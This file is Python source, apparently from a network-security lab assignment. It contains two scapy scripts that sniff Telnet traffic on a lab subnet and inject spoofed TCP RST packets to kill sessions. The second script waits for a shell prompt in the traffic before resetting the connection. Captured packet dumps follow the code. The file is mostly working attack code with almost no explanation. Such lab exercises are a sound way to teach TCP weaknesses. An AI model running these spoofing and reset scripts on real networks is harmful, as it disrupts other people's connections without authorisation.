#! /usr/bin/python3
import sys
from scapy.all import *


def spoof(pkt):
    old_tcp = pkt[TCP]

    ip = IP(src="10.9.0.6", dst="10.9.0.5")
    tcp = TCP(sport=23, dport=old_tcp.sport, flags="R", seq=old_tcp.ack)
    pkt = ip / tcp
    send(pkt, verbose=0)


myFilter = "tcp and src host 10.9.0.6 and dst host 10.9.0.5 and dst port 23"
sniff(filter=myFilter, prn=spoof)


# Automatic Packet Sniffing
# Jettapol Tuetrakul
# jt5326@nyu.edu

from scapy.all import *


def reset_packet(pkt):
    sniffed_ip = pkt[IP]  # Get Sniffed IP
    sniffed_tcp = pkt[TCP]  # Get Sniffed TCP

    # print packet details
    print(f"src ip: {sniffed_ip.src}")
    print(f"src dst: {sniffed_ip.dst}")
    print(f"src port: {sniffed_tcp.sport}")
    print(f"dest port: {sniffed_tcp.dport}")
    print(f"seq: {sniffed_tcp.seq}")
    print(f"ack: {sniffed_tcp.ack}")
    print(f"flags: {sniffed_tcp.flags}")
    print(f"payload: {sniffed_tcp.payload}")

    # Looking for a TELNET packet with PA flag and a payload that includes ":~$"
    # which signifies an established Telnet connection
    if (
        sniffed_tcp.sport == 23
        and sniffed_tcp.flags == "PA"
        and ":~$" in str(sniffed_tcp.payload)
    ):  # Found Established Telnet Connection
        print("==>reseting packet")
        # construct a packet and launch RST Attack
        ip = IP(src=sniffed_ip.src, dst=sniffed_ip.dst)  # Constructing IP
        new_seq = sniffed_tcp.seq + len(sniffed_tcp.payload)  # Calculate new SEQ number
        tcp = TCP(
            sport=23, dport=sniffed_tcp.dport, flags="R", seq=new_seq
        )  # Constructing TCP
        new_pkt = ip / tcp  # Constructing RST packet
        send(new_pkt, verbose=0)  # Send RST packet
        print("==>reset!!")


f = "tcp port 23"
sniff(
    iface="br-bd9c03445dd4", filter=f, prn=reset_packet
)  # Sniff packet from assigned interface


"""
<bound method Packet.summary of 
sport=51206 
dport=telnet 
seq=79706923 
ack=3970735999 
dataofs=8 
reserved=0 
flags=FA 
window=502 
chksum=0x1444 
urgptr=0 
options=[('NOP', None), ('NOP', None), ('Timestamp', (1646092762, 3130590609))] |>>

"""


"""
bound method Packet.summary of 
<IP  
version=4 
ihl=5 
tos=0x10 
len=52 
id=7308 
flags=DF 
frag=0 
ttl=64 
proto=tcp 
chksum=0xa0b 
src=10.9.0.7
dst=10.9.0.5 
|<TCP  sport=51210 dport=telnet seq=2005945019 ack=2037921318 dataofs=8 reserved=0 flags=A window=501 chksum=0x1444 urgptr=0 options=[('NOP', None), ('NOP', None), ('Timestamp', (1646396947, 3130894793))] |>>>

"""

"""
<bound method 
Packet.show of 
<Ether  dst=02:42:0a:09:00:05 src=02:42:0a:09:00:07 type=IPv4 |
<IP  version=4 ihl=5 tos=0x10 len=52 id=62356 flags=DF frag=0 ttl=64 proto=tcp chksum=0x3302 src=10.9.0.7 dst=10.9.0.5 |
<TCP  sport=51214 dport=telnet seq=1305998283 ack=1256719508 dataofs=8 reserved=0 flags=A window=501 chksum=0x1444 urgptr=0 options=[('NOP', None), ('NOP', None), ('Timestamp', (1646642523, 3131140369))] |>>>>

"""
